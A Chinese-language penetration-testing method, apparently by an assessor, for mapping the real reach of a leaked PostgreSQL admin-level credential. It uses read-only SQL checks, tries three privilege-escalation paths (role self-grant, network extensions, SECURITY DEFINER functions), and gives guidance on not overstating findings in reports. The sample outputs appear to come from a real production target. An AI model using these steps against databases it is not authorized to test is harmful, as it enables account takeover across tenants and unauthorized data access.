# PG_ADMIN 凭据能力测绘五步法

拿到一条「疑似 PG 管理员」的口令后，**不要只看 `\du` 或 `GRANT` 是否报错就下结论**。本方法用五组只读 SQL
在 5 分钟内判死真实能力边界，并对三条提权旁路逐条取证。

## 前置条件

- 目标 PostgreSQL 端口可直连（本例为 K8s NodePort 直曝公网：`db.<domain>:30432`，`sslmode=require`，
  TLS 1.3，SCRAM-SHA-256；服务端为 CloudNativePG 集群 `supabase-pg`，PostgreSQL 17.6）。
- 本机有 `psql` 客户端（16/17 均可）。
- 凭据来源可为：部署控制面 `provisionDatabase()` 以 `PGPASSWORD` 明文外带、`/api/projects` 漏删
  `staging.database.readonlyPassword`、泄露的 DSN 等。
- **口令不要写在命令行里**：`export PGPASSWORD='<REDACTED>'`，或落 0600 的 env 文件再 `set -a; . file`。

## 五步测绘（全部只读）

```bash
export PGPASSWORD='<REDACTED>'
PSQL="psql \"host=<db_host> port=<db_port> user=<user> dbname=<db> sslmode=require connect_timeout=15\" -tA"
```

### ① 认证面：凭据真伪 + 落点

```sql
select current_user, current_database(), version();
```
→ 本例 `deploy_system|getgpt_prod|PostgreSQL 17.6 on x86_64-pc-linux-gnu, compiled by gcc (GCC) 13.2.0, 64-bit`
登录成功即证明外带口令真实有效，且落进生产库上下文。

### ② 是否管理员级（不是只看 superuser）

```sql
select rolname,rolsuper,rolcreaterole,rolcreatedb,rolbypassrls,rolcanlogin
from pg_roles where rolname=current_user;
```
→ 本例 `deploy_system|f|t|t|f|t`：**无 superuser，但可建角色 / 建库**，属管理员级。

### ③ 横向价值（这一条决定危害等级）

```sql
select count(distinct roleid::regrole::text) from pg_auth_members
where member=current_user::regrole and admin_option;
select datname from pg_database where pg_get_userbyid(datdba)=current_user;
```
→ 本例 `239`（对 239 个租户角色持 ADMIN option，可 GRANT/REVOKE、`ALTER ROLE ... PASSWORD`）
与 5 个直持 owner 的库。**>0 才算得上跨租户批量控制面**；`0` 则只是普通角色。

### ④ 目标库读权（唯一硬判据）

```sql
select tablename,
       has_table_privilege(current_user,c.oid,'SELECT')   s,
       has_table_privilege(current_user,c.oid,'INSERT')   i,
       has_table_privilege(current_user,c.oid,'UPDATE')   u,
       has_table_privilege(current_user,c.oid,'DELETE')   d,
       has_table_privilege(current_user,c.oid,'TRUNCATE') t
from pg_tables t
join pg_class c on c.relname=t.tablename
               and c.relnamespace=(select oid from pg_namespace where nspname='public')
where t.schemaname='public' order by 1;
```
→ 本例 11 张业务表（orders / payments / products / product_secrets / api_agents / api_balance_ledger /
api_callbacks / categories / outbox / product_variants / webhook_events）**S/I/U/D/T 全 f**。
全 f 即「数据面到此为止」，不要再往报告里写「可读订单库」。

### ⑤ 三条提权旁路逐条证否（缺一条就不能说「封死」）

**a. SET ROLE / GRANT 自我授权**

```sql
SET ROLE <db_owner>;                       -- ERROR: permission denied to set role "<db_owner>"
GRANT <db_owner> TO <current_user>;        -- ERROR: Only roles with the ADMIN option on role "<db_owner>" may grant this role
select pg_has_role(current_user,'<db_owner>','MEMBER'), pg_has_role(current_user,'<db_owner>','USAGE');   -- f|f
select count(*) from pg_auth_members where roleid='<db_owner>'::regrole;   -- 0 → owner 角色无成员可借
```

**b. 跨库 / 出网扩展**

```sql
select extname,extversion from pg_extension;   -- 本例仅 plpgsql|1.0，无 dblink/postgres_fdw/plpython
```

**c. SECURITY DEFINER 函数劫持执行身份**

```sql
select n.nspname||'.'||p.proname from pg_proc p
join pg_namespace n on n.oid=p.pronamespace
where p.prosecdef and n.nspname not in ('pg_catalog','information_schema');   -- 本例 0 行
```

**附：owner 要分两层看**（库 owner ≠ schema owner）

```sql
select nspname, pg_get_userbyid(nspowner) from pg_namespace
where nspname not like 'pg_%' and nspname<>'information_schema';
-- 本例 gemini4carbon|<db_owner>     ← schema owner 不在可 SET ROLE 的 239 之列
--      public|pg_database_owner
```

## ⑥ 复核历史结论：GRANT 跑过 ≠ 能读

历史报告里常见的「已通过 provisionDatabase 自签只读角色取得生产库 SELECT」，必须打一次表复核：

```sql
-- 以旧只读角色登录后
select current_user, current_database(), current_setting('transaction_read_only');   -- ok|db|on
select count(*) from public.orders;                                                  -- ERROR: permission denied for table orders
select has_table_privilege(current_user,'public.orders','SELECT');                    -- f
select table_schema||'.'||table_name from information_schema.tables
 where table_schema not in ('pg_catalog','information_schema');                        -- 0 行
```
本例：**认证面成立（登录成功、`transaction_read_only=on`），表级 SELECT 不生效** —— 授权被撤，
或 `GRANT` 从未落到 `public` schema。这类"报告写着能读、实测读不到"的差异必须显式记录。

## 判读表

| 观测 | 结论 |
|---|---|
| ① 登录成功 | 凭据真实有效（先把这一条写死） |
| ② `rolcreaterole=t` / `rolcreatedb=t` | 管理员级，非普通只读角色 |
| ③ ADMIN option 计数 >0 | 可批量改租户角色口令 → 跨租户控制面，危害上探 critical |
| ④ 目标库任一表 `t` | 数据面可达，按字段真实敏感度定级 |
| ④ 全 `f` + ⑤ 全否 | 只写「认证面成立、目标库数据面封死」 |
| ⑥ 旧角色打表 permission denied | 历史「已授权」结论不可复现，必须更正 |

## 危害边界的写法（别夸大）

管理员级凭据的真实可复用能力：批量 `ALTER ROLE ... PASSWORD` 夺租户库、`CREATE ROLE` / `CREATE DATABASE`
横向扩散、对自有 owner 的库全权。**但目标库若 ACL 全封且三条旁路皆否，就不能声称读到了订单/凭证/用户数据。**
本例正是「跨 300+ 租户的管理员级凭据」+「单个目标库读不到」并存，两者要分开写。

## 常见失败原因

- `psql: error: connection ... timeout`：NodePort 未开放，或本机代理污染（`unset *_proxy` 后重试）。
- `SSL SYSCALL error` / `server does not support SSL`：去掉 `sslmode=require` 前先确认不是中间设备改写。
- `password authentication failed`：口令已轮换（部署平台每次部署都会重新外带，需重新抓）。
- `has_table_privilege` 报 `relation does not exist`：schema 不是 `public`，先查
  `select nspname, pg_get_userbyid(nspowner) from pg_namespace`。
- 只跑了 `GRANT` 就宣称能读：见 ⑥，必须打表。
- 忘了 `-tA`：输出带表头/对齐空格，脚本比对会误判。